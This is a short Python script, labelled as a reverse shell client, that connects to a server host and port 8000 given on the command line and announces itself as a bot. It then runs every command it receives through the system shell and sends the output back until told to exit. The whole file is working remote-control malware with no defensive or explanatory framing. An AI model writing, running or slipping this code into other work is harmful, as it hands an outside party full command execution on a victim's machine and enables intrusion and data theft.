#reverse_shell_client
import sys
from subprocess import Popen, PIPE
from socket import *
import time


serverName = sys.argv[1]
serverPort = 8000

clientSocket = socket(AF_INET, SOCK_STREAM)
clientSocket.connect((serverName, serverPort))
clientSocket.send('Bot reporting for duty'.encode())


def execute_command(command):
    try:
        proc = Popen(command, shell=True, stdout=PIPE, stderr=PIPE)
        output, error = proc.communicate(timeout=10)

        return (output + error).decode('utf-8', errors='ignore')

    except Exception as e:
        return str(e)


while True:
    command = clientSocket.recv(4064).decode().strip()

    if command.lower() == "exit":
        break

    result = execute_command(command)

    if not result:
        result = "Command executed successfully (no output)"

    clientSocket.send(result.encode())

    time.sleep(0.1)  # Small delay to prevent potential race conditions

clientSocket.close()